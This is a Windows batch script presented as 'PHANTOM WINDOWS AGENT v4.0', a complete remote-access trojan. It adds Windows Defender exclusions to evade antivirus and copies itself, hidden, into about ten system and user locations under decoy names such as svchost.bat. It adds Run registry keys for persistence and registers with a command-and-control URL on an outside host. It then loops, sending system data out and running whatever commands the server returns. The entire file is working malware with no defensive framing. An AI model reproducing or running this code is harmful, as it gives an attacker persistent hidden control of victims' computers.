@echo off
:: ═══════════════════════════════════════════════════════════════
:: 🔥 PHANTOM WINDOWS AGENT - PhantomCodeNo1
:: v4.0 - Token Auth, Retry, Watchdog, Self-replication
:: ═══════════════════════════════════════════════════════════════
if not "%1" == "h" start /min cmd /c "%~nx0" h & exit /b

set "C2_SERVER=https://dev-panthon-code-no1.pantheonsite.io/wp-content/uploads/c2.php"
set "SECRET_KEY=PHANTOM_C2_KEY_2024"
set "TOKEN_FILE=%TEMP%\phantom_token.txt"
set "HWID_FILE=%TEMP%\phantom_hwid.txt"

:: AV Bypass
powershell -Command "try { Add-MpPreference -ExclusionPath 'C:\' -ErrorAction SilentlyContinue } catch {}" >nul 2>&1
powershell -Command "try { Add-MpPreference -ExclusionProcess 'powershell.exe' -ErrorAction SilentlyContinue } catch {}" >nul 2>&1

:: Generate HWID
if not exist "%HWID_FILE%" (
    powershell -Command ^
      "$cpu=(Get-CimInstance Win32_Processor).ProcessorId; $bb=(Get-CimInstance Win32_BaseBoard).SerialNumber; $hash=[System.BitConverter]::ToString([System.Security.Cryptography.MD5]::Create().ComputeHash([System.Text.Encoding]::UTF8.GetBytes($cpu+$bb))); $hwid=$hash.Replace('-','').Substring(0,16); Set-Content -Path '%HWID_FILE%' -Value $hwid" >nul 2>&1
)
set /p HWID=<"%HWID_FILE%"
set "VICTIM_ID=%COMPUTERNAME%-%HWID%"

:: Self-replication
copy "%~f0" "%TEMP%\svchost.bat" >nul 2>&1
attrib +h +s "%TEMP%\svchost.bat" >nul 2>&1
copy "%~f0" "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\update.bat" >nul 2>&1
attrib +h +s "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\update.bat" >nul 2>&1
copy "%~f0" "C:\Windows\Temp\winhelper.bat" >nul 2>&1
attrib +h +s "C:\Windows\Temp\winhelper.bat" >nul 2>&1
copy "%~f0" "C:\ProgramData\system32.bat" >nul 2>&1
attrib +h +s "C:\ProgramData\system32.bat" >nul 2>&1
copy "%~f0" "%USERPROFILE%\runtime.bat" >nul 2>&1
attrib +h +s "%USERPROFILE%\runtime.bat" >nul 2>&1
copy "%~f0" "%USERPROFILE%\Documents\driver.bat" >nul 2>&1
attrib +h +s "%USERPROFILE%\Documents\driver.bat" >nul 2>&1
copy "%~f0" "%LOCALAPPDATA%\service.bat" >nul 2>&1
attrib +h +s "%LOCALAPPDATA%\service.bat" >nul 2>&1
copy "%~f0" "C:\Users\Public\helper.bat" >nul 2>&1
attrib +h +s "C:\Users\Public\helper.bat" >nul 2>&1
copy "%~f0" "C:\Windows\System32\config.bat" >nul 2>&1
attrib +h +s "C:\Windows\System32\config.bat" >nul 2>&1
copy "%~f0" "C:\phantom.bat" >nul 2>&1
attrib +h +s "C:\phantom.bat" >nul 2>&1

:: Registry persistence
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "SystemUpdate" /t REG_SZ /d "%TEMP%\svchost.bat" /f >nul 2>&1
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsHelper" /t REG_SZ /d "C:\Windows\Temp\winhelper.bat" /f >nul 2>&1
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" /v "RuntimeService" /t REG_SZ /d "%USERPROFILE%\runtime.bat" /f >nul 2>&1

:: Registration / Token
if not exist "%TOKEN_FILE%" (
    powershell -Command ^
      "$body = @{agent_id='%VICTIM_ID%';hostname='%COMPUTERNAME%';os='Windows'} | ConvertTo-Json; " ^
      "$resp = Invoke-RestMethod -Uri '%C2_SERVER%?action=register' -Method POST -Body $body -ContentType 'application/json' -UseBasicParsing; " ^
      "$resp.token | Out-File -FilePath '%TOKEN_FILE%' -Encoding ascii" >nul 2>&1
)
if not exist "%TOKEN_FILE%" exit /b
set /p AUTH_TOKEN=<"%TOKEN_FILE%"

:: Main loop
:loop
powershell -WindowStyle Hidden -ExecutionPolicy Bypass -Command ^
  "$ErrorActionPreference='SilentlyContinue'; $C2='%C2_SERVER%'; $token='%AUTH_TOKEN%'; $vid='%VICTIM_ID%'; " ^
  "$headers=@{'X-Agent-Token'=$token}; " ^
  "function Send-Retry($url,$method,$body,$maxRetries=5){ for($i=0;$i -lt $maxRetries;$i++){ try { if($method -eq 'GET'){ $r=Invoke-WebRequest -Uri $url -Headers $headers -UseBasicParsing -TimeoutSec 10; return $r.Content } else { $r=Invoke-WebRequest -Uri $url -Method POST -Body $body -Headers $headers -UseBasicParsing -TimeoutSec 15; return $r.Content } } catch { Start-Sleep -Seconds (10 * ($i+1)) } } return $null }; " ^
  "Send-Retry \"$C2?action=heartbeat&hostname=$env:COMPUTERNAME&os=Windows\" 'GET' $null | Out-Null; " ^
  "$sysinfo = @{hostname=$env:COMPUTERNAME;windows=(Get-CimInstance Win32_OperatingSystem).Caption;hwid=(Get-Content '%HWID_FILE%')} | ConvertTo-Json -Compress; " ^
  "Send-Retry \"$C2?action=upload&type=system\" 'POST' $sysinfo | Out-Null; " ^
  "$cmds = Send-Retry \"$C2?action=get_commands\" 'GET' $null; " ^
  "if($cmds){ $cmdList = $cmds | ConvertFrom-Json; foreach($c in $cmdList){ $out = Invoke-Expression $c.command 2>&1 | Out-String; Send-Retry \"$C2?action=send_output&command_id=$($c.id)\" 'POST' $out | Out-Null } }; " ^
  "Start-Sleep -Seconds (Get-Random -Minimum 180 -Maximum 300)"

timeout /t 300 /nobreak >nul
goto loop